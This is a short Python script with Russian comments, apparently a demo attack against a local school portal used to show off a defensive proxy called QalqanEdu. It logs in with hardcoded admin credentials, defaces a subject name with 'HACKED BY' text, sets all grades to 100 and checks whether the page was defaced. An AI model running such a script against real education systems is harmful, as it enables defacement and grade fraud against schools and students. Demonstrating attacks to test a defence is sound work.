"""Атака №1: «взломанная» учётка админа подменяет предмет и ставит всем 100.
python attack_deface.py                      -> через QalqanEdu (порт 8000)
python attack_deface.py http://127.0.0.1:8001 -> напрямую в портал (без защиты, для кадра «до»)"""
import json, sys, requests
BASE = sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:8000"
UA = {"User-Agent": "Mozilla/5.0 (Windows NT 10.0) AdminLaptop"}
r = requests.post(BASE + "/login", data={"user": "admin", "password": "admin123"}, headers=UA, allow_redirects=False)
H = {**UA, "Cookie": "sid=" + r.headers["Set-Cookie"].split(";")[0][4:], "Content-Type": "application/json"}
print(f"[1] Вход под админом: HTTP {r.status_code}")
r = requests.post(BASE + "/api/admin/subject", headers=H, data=json.dumps({"id": 1, "name": "HACKED BY xXx_Anon_xXx"}))
print(f"[2] Подмена названия предмета: HTTP {r.status_code}")
r = requests.post(BASE + "/api/admin/grade", headers=H, data=json.dumps({"value": 100}))
print(f"[3] Всем оценка 100: HTTP {r.status_code}" + ("  <- заблокировано QalqanEdu" if r.status_code == 423 else ""))
p = requests.get(BASE + "/", headers=UA)
print("[4] Что видят посетители:", "ВЗЛОМАННАЯ страница" if "HACKED" in p.text else "чистая страница (эталонная копия)",
      f"[X-Qalqan: {p.headers.get('X-Qalqan', '-')}]")
